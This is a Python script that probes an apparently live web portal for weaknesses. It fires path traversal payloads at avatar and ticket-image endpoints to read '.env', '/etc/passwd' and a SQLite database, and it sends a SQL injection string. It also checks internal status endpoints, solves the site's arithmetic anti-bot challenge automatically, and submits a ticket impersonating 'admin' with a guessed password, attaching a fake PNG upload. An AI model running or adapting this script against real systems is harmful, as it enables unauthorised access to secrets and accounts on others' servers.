import json, time, urllib.request, urllib.error

BASE = 'https://richguyone.com'
out = []

def log(*a):
    s = ' '.join(str(x) for x in a)
    out.append(s); print(s, flush=True)

def req(method, path, data=None, headers=None, raw=False):
    h = {'Accept': '*/*', 'Origin': BASE, 'Referer': BASE + '/tickets', 'User-Agent': 'Mozilla/5.0'}
    if headers: h.update(headers)
    try:
        r = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
        with urllib.request.urlopen(r, timeout=30) as resp:
            b = resp.read()
            return resp.status, dict(resp.headers), b
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()
    except Exception as e:
        return -1, {}, repr(e).encode()

def show(tag, path, st, hd, b):
    log(tag, st, hd.get('Content-Type'), 'len=%d' % len(b), repr(b[:160]))

st, hd, b = req('GET', '/api/avatar?u=admin')
show('AVATAR admin', '/api/avatar?u=admin', st, hd, b)

for u in ['../../.env', '..%2f..%2f.env', '.env', '../../../../etc/passwd',
          '..%2f..%2f.env.local', '....//....//.env', 'admin/../../.env',
          '%2e%2e%2f%2e%2e%2f.env', '..%5c..%5c.env', '../data/portal.sqlite',
          "admin' OR 1=1--", '']:
    p = '/api/avatar?u=' + u
    st, hd, b = req('GET', p)
    show('AVATAR ' + u, p, st, hd, b)

for q in ['id=1', 'id=1&ticketNo=x&key=y', 'id=../../.env', 'id=../../.env&ticketNo=x&key=y',
          'id=../../../etc/passwd&ticketNo=x&key=y', 'id=..%2f..%2f.env&ticketNo=x&key=y',
          'id=1&ticketNo=../../.env&key=y', 'id=1&ticketNo=x&key=../../.env',
          'id=../../data/portal.sqlite&ticketNo=x&key=y']:
    st, hd, b = req('GET', '/api/tickets/public/image?' + q)
    show('IMAGE ' + q, q, st, hd, b)

st, hd, b = req('POST', '/api/tickets/public', json.dumps({'action': 'lookup', 'ticketNo': 'X', 'accessKey': 'Y'}).encode(),
                {'Content-Type': 'application/json'})
show('LOOKUP', '', st, hd, b)

st, hd, b = req('GET', '/api/tickets/public?action=challenge')
show('CHALLENGE', '', st, hd, b)
ch = None
try:
    ch = json.loads(b).get('challenge')
except Exception:
    pass

for p in ['/api/upload-control', '/api/status', '/internal-ops/status']:
    st, hd, b = req('GET', p)
    show('GET ' + p, p, st, hd, b)

if ch:
    q = ch['question']
    import re
    m = re.findall(r'-?\d+', q)
    ans = '0'
    if len(m) >= 2:
        a, b2 = int(m[0]), int(m[1])
        if '+' in q: ans = str(a + b2)
        elif '-' in q: ans = str(a - b2)
        else: ans = str(a * b2)
    log('CH Q', q, 'ans', ans)
    boundary = '----wl958a'
    def part(name, val, fname=None, ctype=None, data=None):
        s = '--%s\r\n' % boundary
        if fname is not None:
            s += 'Content-Disposition: form-data; name="%s"; filename="%s"\r\n' % (name, fname)
            s += 'Content-Type: %s\r\n\r\n' % (ctype or 'application/octet-stream')
        else:
            s += 'Content-Disposition: form-data; name="%s"\r\n\r\n' % name
        return s.encode() + (data if data is not None else val.encode()) + b'\r\n'
    png = b'\x89PNG\r\n\x1a\n' + b'0' * 40
    fields = {
        'action': 'create', 'website': '', 'challengeToken': ch['token'], 'challengeAnswer': ans,
        'verifyMethod': 'password_history', 'category': 'account', 'priority': 'normal',
        'guestAccountRef': 'admin', 'guestHistoricalPassword': 'admin',
        'guestAgentRef': '', 'guestContact': 'guest-demo@example.org',
        'relatedTaskName': '', 'relatedChannelRef': '',
        'title': 'upload probe 1', 'body': 'please check attachment filename handling',
    }
    body = b''
    for k, v in fields.items():
        body += part(k, v)
    body += part('files', None, fname='probe-a.png', ctype='image/png', data=png)
    body += ('--%s--\r\n' % boundary).encode()
    st, hd, b = req('POST', '/api/tickets/public', body, {'Content-Type': 'multipart/form-data; boundary=' + boundary})
    show('CREATE', '', st, hd, b)

log('DONE')
open('wl958a_out.txt', 'w').write('\n'.join(out))
